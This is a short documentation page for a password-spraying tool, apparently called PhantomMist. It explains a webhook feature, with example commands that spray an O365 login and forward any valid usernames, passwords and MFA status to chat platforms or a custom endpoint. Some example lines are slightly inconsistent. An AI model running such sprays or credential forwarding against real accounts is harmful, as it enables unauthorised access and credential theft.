# WebHooks

PhantomMist supports webhooks to notify you when a spray has found a valid set of credentials. By using the domain in the webhook url, PhantomMist will send a formated string to the webhook url to trigger the webhook. The type of webhook is auto detected based on the url host depending on what platform you are sending a webhook to. 

### Supported webhook platforms are: 
- Teams 
- Discord
- Google Chat
- Slack
- Custom endpoints

#### Example:
`phantommist -s o365 -u myuser@outlook.com -p password1 --webhook https://your.webhook.office.com/webho...`


## Custom endpoints(expirimental)
To send webhooks to custom endpoints, you need to use the `--webhookcard` flag.

Placeholders have been allocated for each exportable item: 
```
-%- TARGET -%-
-%- USERNAME -%-
-%- PASSWORD -%-
-%- MFA -%-
```

#### Example ( with multiline shell support ): 
```
phantommist -s 0365 -u myuser@mydomain.com -p password1 --webhook https://webhook.mydomain.com/webhookurl/sumbithere \
--webhookcard "Target: -% TARGET -%-
-%- USERNAME -%-
-%- PASSWORD -%-
-%- MFA -%-"
```
